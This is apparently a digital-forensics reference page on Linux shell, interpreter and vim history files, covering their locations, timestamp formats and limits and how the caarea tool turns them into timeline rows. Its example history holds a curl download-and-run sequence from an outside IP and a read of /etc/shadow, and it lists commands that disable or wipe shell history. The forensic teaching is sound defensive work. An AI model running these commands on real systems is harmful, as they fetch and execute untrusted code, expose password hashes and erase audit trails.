---
layout: post
title: "Shell histories on Linux: what was typed, and when you can date it"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 310
lang: en
ref: linux-shell-histories
tags: [linux, history, execution, artifacts]
description: "The history files of bash, zsh, fish, tcsh, interpreters and vim: where they are, which ones carry a time per command, what the row time is when they do not, and how attackers avoid them."
comments: true
---

An interactive shell saves the commands a user types into a file in the user's home. The file answers one question: **which commands did this account type in a terminal**. It is the only common Linux source that holds the exact text of the command, with its pipes and redirections, without any audit configuration. Its weak point is time: many history files have no time per command.

## Where it lives

| Program | File | Time per command |
|---------|------|------------------|
| bash | `~/.bash_history` | Only when `HISTTIMEFORMAT` is set: a line `#<epoch>` before each command |
| zsh | Usually `~/.zsh_history` (the path is the value of `HISTFILE`) | Only with the option `EXTENDED_HISTORY`: `: <epoch>:<seconds>;<command>` |
| fish | `~/.local/share/fish/fish_history` | Always: `- cmd: <command>` followed by `when: <epoch>` |
| tcsh | `~/.history` | A line `#+<epoch>` before each command |
| ksh, BusyBox ash | `~/.sh_history`, `~/.ash_history` | No |
| python, mysql, psql, sqlite3, node, irb, redis-cli | `~/.python_history`, `~/.mysql_history`, `~/.psql_history`, `~/.sqlite_history`, `~/.node_repl_history`, `~/.irb_history`, `~/.rediscli_history` | No |
| less | `~/.lesshst` | No |
| vim | `~/.viminfo` | Not used by caarea |

For root the home is `/root`. Nothing has to be installed. The file exists once the account has closed an interactive session of that program.

## What it records

| Element | Meaning |
|---------|---------|
| Command line | The text as typed, one command per line. In zsh a command of several lines ends each line but the last with a backslash |
| `#<epoch>` (bash), `#+<epoch>` (tcsh) | Seconds since 1970, **UTC**: when the command was entered |
| `: <epoch>:<seconds>;` (zsh) | Start time in epoch seconds and how long the command took |
| `when: <epoch>` (fish) | When the command was entered |
| Position in the file | The order in which the commands were saved |

The file has no user field. The user is the owner of the home where the file is. It has no host, no working directory, no exit code and no terminal.

Interpreter histories hold statements of that program, not shell commands. A line in `.mysql_history` is an SQL statement. `.lesshst` has a `.search` section (patterns searched) and a `.shell` section (commands run with `!` from inside `less`). `.viminfo` holds the `:` commands typed in vim and the files that were edited.

**When there is no time per command**, the only time available is the last write time of the file. For bash that is normally when the last session that saved history ended. Every command in the file is then older than or equal to that time, and nothing more precise can be said.

## What you can state and what you cannot

You can state:

- The account typed that text in an interactive session.
- With stamps: when each command was entered.
- Without stamps: the order of the commands and that all of them are not later than the file time.

You cannot state:

- That the command worked. Typos and failed commands are saved too.
- That the list is complete. bash writes the file when the shell exits. A session still open, or a shell killed with `kill -9`, has written nothing.
- Anything about non-interactive execution. A command sent with `ssh host 'command'`, a script, a cron job or a webshell does not go through the history.
- That the lines are in typing order across sessions. With two terminals open at once, each one saves its commands when it exits, so the order in the file is not the order in which they were typed.

Retention: bash keeps `HISTFILESIZE` lines and drops the oldest. With `HISTCONTROL=ignorespace` or `ignoreboth`, a command that starts with a space is not saved.

How attackers avoid it:

```bash
unset HISTFILE                 # this session saves nothing
export HISTFILE=/dev/null      # same effect
export HISTSIZE=0              # keeps no commands in memory
set +o history                 # stops recording from here on
history -c                     # empties the list in memory
ln -sf /dev/null ~/.bash_history
```

The file is plain text owned by the user. It can also be edited or deleted. A `.bash_history` that is empty, missing or linked to `/dev/null` on an account with logins is itself a finding.

## A worked example

`/home/alice/.bash_history`, with `HISTTIMEFORMAT` set:

```
#1796247790
curl -s http://198.51.100.7/x -o /tmp/.x
#1796247803
chmod +x /tmp/.x; /tmp/.x
```

`/home/bob/.zsh_history`, without `EXTENDED_HISTORY`. The file was last written on 2026-12-02 at 22:10:31 UTC:

```
sudo -l
cat /etc/shadow
```

The rows caarea writes:

```csv
"2026-12-02T21:43:10.000000Z","web01","linux:shell:bash_history",0,"live","alice","","curl","bash","alice","",0,"curl -s http://198.51.100.7/x -o /tmp/.x","home/alice/.bash_history",,,,,
"2026-12-02T21:43:23.000000Z","web01","linux:shell:bash_history",0,"live","alice","","chmod","bash","alice","",0,"chmod +x /tmp/.x; /tmp/.x","home/alice/.bash_history",,,,,
"2026-12-02T22:10:31.482117Z","web01","linux:shell:zsh_history",0,"live","bob","","sudo","zsh","bob","",0,"sudo -l","home/bob/.zsh_history",,,,,
"2026-12-02T22:10:31.482117Z","web01","linux:shell:zsh_history",0,"live","bob","","cat","zsh","bob","",0,"cat /etc/shadow","home/bob/.zsh_history",,,,,
```

How to read them:

- The two rows of `alice` have real times: 21:43:10 and 21:43:23. They can be placed between other events.
- The two rows of `bob` share one time, the last write of the file. Do not read 22:10:31 as the moment `cat /etc/shadow` ran. Read it as: not later than 22:10:31.
- `processname` is the first word of the line. In the second row it is `chmod`, but the line also runs `/tmp/.x`. Always read `commandline`.
- `subject_username` comes from the path: `home/alice`. A history outside a `home/<user>` or `root` folder gives `unknown`.
- `pid` is 0 and `parentprocessname` is the shell. A history has no process identifiers.

## How caarea reads it

caarea finds the files by name anywhere in the evidence.

| `artifact` | Files |
|------------|-------|
| `linux:shell:bash_history` | `.bash_history`, `.sh_history`, `.ash_history`, `.history` (`#<epoch>` and `#+<epoch>` lines are used as the time of the next command) |
| `linux:shell:zsh_history` | `.zsh_history`, extended or plain |
| `linux:shell:fish_history` | `fish_history` |
| `linux:repl:python_history`, `linux:repl:mysql_history`, `linux:repl:psql_history`, `linux:repl:sqlite_history`, `linux:repl:node_history`, `linux:repl:irb_history`, `linux:repl:redis_history` | The interpreter histories. `processname` is the interpreter and `commandline` the statement |
| `linux:pager:less_history`, `linux:pager:less_shell` | `.lesshst`: searches, and commands run with `!` |
| `linux:editor:vim_command`, `linux:editor:vim_file_edit` | `.viminfo`: `:` commands and edited files |

Rows without a stamp take the last write time of the file. That time is only as good as the collection: a copy that did not keep the modification times gives the time of the copy. Rows that are equal in every column are written once, so a command repeated in a history without stamps appears a single time.

```bash
caarea -d <folder> -o timeline.csv
```

The rest of the sources and options are in [caarea: what ran on that machine](/en/tools/caarea-execution/).

## Quick reference

| | |
|---|---|
| **Location** | `~/.bash_history`, `~/.zsh_history`, `~/.local/share/fish/fish_history`, `~/.history`, interpreter histories, `~/.viminfo` |
| **Answers** | What an account typed in an interactive session |
| **Time** | Epoch, UTC, only with `HISTTIMEFORMAT` (bash), `EXTENDED_HISTORY` (zsh), always in fish and tcsh. Otherwise the file's last write time |
| **Does not record** | Exit code, working directory, non-interactive commands |
| **Avoided with** | `unset HISTFILE`, `HISTFILE=/dev/null`, `HISTSIZE=0`, `set +o history`, a leading space with `ignorespace` |
| **caarea `artifact`** | `linux:shell:*`, `linux:repl:*`, `linux:pager:*`, `linux:editor:*` |
